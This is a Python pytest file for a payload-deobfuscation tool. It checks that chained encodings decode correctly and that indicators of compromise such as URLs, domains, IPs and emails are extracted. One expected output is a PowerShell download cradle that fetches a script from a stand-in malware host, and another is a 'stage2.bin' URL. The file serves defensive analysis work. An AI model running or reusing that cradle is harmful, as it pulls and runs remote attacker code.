"""Chained-layer fixtures and IOC layering."""

from __future__ import annotations

from pathlib import Path

import pytest

from decodedesk.core import analyze, main_path

FIXTURES = Path(__file__).resolve().parent / "fixtures"

CHAINS = [
    (
        "chain_b64_gzip.txt",
        ["input", "base64", "gzip_inflate"],
        "Nested payload: https://cdn.example.org/stage2.bin from 203.0.113.42",
        {
            ("url", "https://cdn.example.org/stage2.bin"),
            ("domain", "cdn.example.org"),
            ("ipv4", "203.0.113.42"),
        },
    ),
    (
        "chain_hex_b64.txt",
        ["input", "hex", "base64"],
        "Hex then base64: https://example.org/nested and admin@example.net",
        {
            ("url", "https://example.org/nested"),
            ("domain", "example.org"),
            ("email", "admin@example.net"),
        },
    ),
    (
        "chain_url_ps.txt",
        ["input", "url_percent", "powershell_deobfuscate"],
        "(New-Object Net.WebClient).DownloadString('http://malware.example.com/oneliner.ps1')",
        {
            ("url", "http://malware.example.com/oneliner.ps1"),
            ("domain", "malware.example.com"),
        },
    ),
]


@pytest.mark.parametrize(("name", "chain", "final_output", "iocs"), CHAINS)
def test_chain_fixture(
    name: str, chain: list[str], final_output: str, iocs: set[tuple[str, str]]
) -> None:
    analysis = analyze((FIXTURES / name).read_bytes(), depth=5)
    assert analysis.entropy_summary["main_chain"] == chain
    assert main_path(analysis.root)[-1].output == final_output
    assert {(ioc.type, ioc.value) for ioc in analysis.iocs} == iocs


def test_ioc_layers_track_decoded_depth() -> None:
    analysis = analyze((FIXTURES / "chain_url_ps.txt").read_bytes(), depth=5)
    by_value = {ioc.value: ioc for ioc in analysis.iocs}
    assert by_value["malware.example.com"].layers == ["2:powershell_deobfuscate"]
    assert by_value["http://malware.example.com/oneliner.ps1"].layers == [
        "2:powershell_deobfuscate"
    ]


def test_all_chains_finish_within_five_levels() -> None:
    for name, _, _, _ in CHAINS:
        analysis = analyze((FIXTURES / name).read_bytes(), depth=5)
        assert analysis.entropy_summary["max_depth"] == 2
        assert analysis.entropy_summary["nodes"] == 3
